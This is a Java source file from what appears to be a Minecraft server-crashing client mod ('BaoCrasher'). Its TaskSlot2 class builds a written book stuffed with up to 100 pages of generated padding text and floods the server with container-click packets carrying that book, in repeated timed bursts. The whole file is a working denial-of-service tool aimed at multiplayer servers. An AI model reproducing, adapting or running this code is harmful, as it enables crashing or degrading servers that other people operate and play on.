package com.baosmp.baocrashv10.tasks;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import com.baosmp.baocrashv10.helpers.PatternHelper;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.client.MinecraftClient;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtByte;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class TaskSlot2 implements NetTask {

    private static final MinecraftClient mc = MinecraftClient.getInstance();

    @Override public String name() { return "Slot2"; }
    @Override public String description() { return "Container click metadata [extra]"; }
    @Override public String[] argNames() { return new String[]{"packets", "chars", "pages", "sleepMs", "loops"}; }

    @Override
    public void run(String[] args) {
        int packets  = args.length > 0 ? Integer.parseInt(args[0]) : 100;
        int chars    = args.length > 1 ? Integer.parseInt(args[1]) : 500;
        int pages    = args.length > 2 ? Integer.parseInt(args[2]) : 50;
        long sleep   = args.length > 3 ? Long.parseLong(args[3])   : 1500;
        int loops    = args.length > 4 ? Integer.parseInt(args[4]) : 10;

        String pageText = PatternHelper.cap(PatternHelper.generate(Math.min(chars, 700), "BOOST1"), 1024);
        NbtCompound root = new NbtCompound();
        NbtList pageList = new NbtList();
        for (int i = 0; i < Math.min(pages, 100); i++) pageList.add(NbtString.of(pageText));
        root.putString("author", "bao");
        root.putString("title", "book");
        root.putByte("resolver", (byte) 0);
        root.put("pages", pageList);

        ItemStack book = new ItemStack(Items.WRITTEN_BOOK);
        book.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));

        AtomicInteger check = new AtomicInteger(0);
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor(r -> {
            Thread t = new Thread(r, "BaoCrasher-Slot2"); t.setDaemon(true); return t;
        });
        ex.scheduleAtFixedRate(() -> {
            if (check.get() >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            PacketHelper.onClient(() -> {
                if (mc.player == null) return;
                int syncId = mc.player.currentScreenHandler.syncId;
                int rev = mc.player.currentScreenHandler.getRevision();
                for (int i = 0; i < packets; i++) {
                    PacketHelper.send(new ClickSlotC2SPacket(
                        syncId, rev, 1, 0, SlotActionType.THROW, book, Int2ObjectMaps.emptyMap()));
                }
            });
            check.incrementAndGet();
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }
}